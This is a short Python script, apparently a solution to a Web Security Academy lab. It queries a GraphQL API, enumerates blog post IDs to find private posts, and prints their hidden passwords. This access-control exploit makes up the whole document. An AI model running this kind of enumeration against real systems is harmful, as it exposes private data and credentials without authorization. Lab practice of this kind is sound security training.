import requests

URL = "https://0a470055037df3d88073713e000f005e.web-security-academy.net/"
GRAPHQL_URL = f"{URL.rstrip('/')}/graphql/v1"


def execute_query(query):
    response = requests.post(
        GRAPHQL_URL,
        json={"query": query},
        timeout=10,
    )
    return response.json().get("data") or {}


def get_all_blog_posts():
    query = """
    {
        getAllBlogPosts {
            id
            title
            isPrivate
        }
    }
    """
    return execute_query(query).get("getAllBlogPosts") or []


def get_blog_post(post_id):
    query = f"""
    {{
        getBlogPost(id: {post_id}) {{
            id
            title
            isPrivate
            postPassword
        }}
    }}
    """
    return execute_query(query).get("getBlogPost")


def main():
    posts = get_all_blog_posts()

    print("Public posts:")

    for post in posts:
        print(f"ID: {post['id']} | {post['title']}")

    print("\nSearching for private posts...")

    for post_id in range(1, 20):
        post = get_blog_post(post_id)

        if post and post["isPrivate"]:
            print("\nPrivate post found!")
            print(f"ID: {post['id']}")
            print(f"Title: {post['title']}")
            print(f"Password: {post['postPassword']}")
            print(f"URL: {URL.rstrip('/')}/post?postId={post_id}")


if __name__ == "__main__":
    main()